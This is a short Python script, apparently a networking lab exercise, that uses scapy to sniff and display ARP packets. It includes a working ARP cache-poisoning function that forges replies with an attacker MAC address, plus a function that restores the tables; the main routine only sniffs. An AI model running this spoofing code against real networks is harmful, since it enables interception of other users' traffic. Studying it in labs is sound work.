from scapy.all import *
from scapy.layers.l2 import ARP, Ether
import time

def listen_arp_request() -> PacketList:
    pkt = sniff(filter="arp", count = 1)
    return pkt

def inspect_arp_packet(pkt: Packet):
    pkt[ARP].show()

def transmit_arp_packet(pkt: Packet):
    sendp(pkt)

def create_arp_request(target_ip: str):
    pkt = ARP(op=1, pdst=target_ip)
    return pkt

def get_mac(target_ip: str):
    arp_request = create_arp_request(target_ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")

    # combines the two protocol layers
    pkt = broadcast / arp_request

    # sends the packet and waits for a response
    answered_list = srp(pkt, timeout=1, verbose=False)[0]

    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        return None

def spoof(target_ip: str, spoofed_ip: str, attacker_mac: str, iface: str):

    target_mac = get_mac(target_ip)

    if target_mac is None:
        print(f"Could not find the MAC address for {target_ip}")
        return

    # Creates a spoofed ARP reply 
    arp_reply = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoofed_ip, hwsrc=attacker_mac)

    # combines the ARP reply with an Ethernet frame and transmits it
    sendp(Ether(dst=target_mac) / arp_reply, iface=iface, verbose=False)

def restore(victim_ip: str, victim_mac: str, gateway_ip: str, gateway_mac: str, iface: str):
    """
    Restore ARP tables by undoing the ARP poisoning.
    """
    sendp(Ether(dst=victim_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac, pdst=victim_ip, hwdst=victim_mac), iface=iface, verbose=False)
    sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=victim_ip, hwsrc=victim_mac, pdst=gateway_ip, hwdst=gateway_mac), iface=iface, verbose=False)

    time.sleep(3)


def main():
    
    print()

    getting_traffic = True
    mac_address = "00:11:22:33:44:55"

    while getting_traffic:

        pkts = listen_arp_request()

        if not pkts:
            continue

        pkt = pkts[0]

        inspect_arp_packet(pkt)

        getting_traffic = False

if __name__ == "__main__":
    main()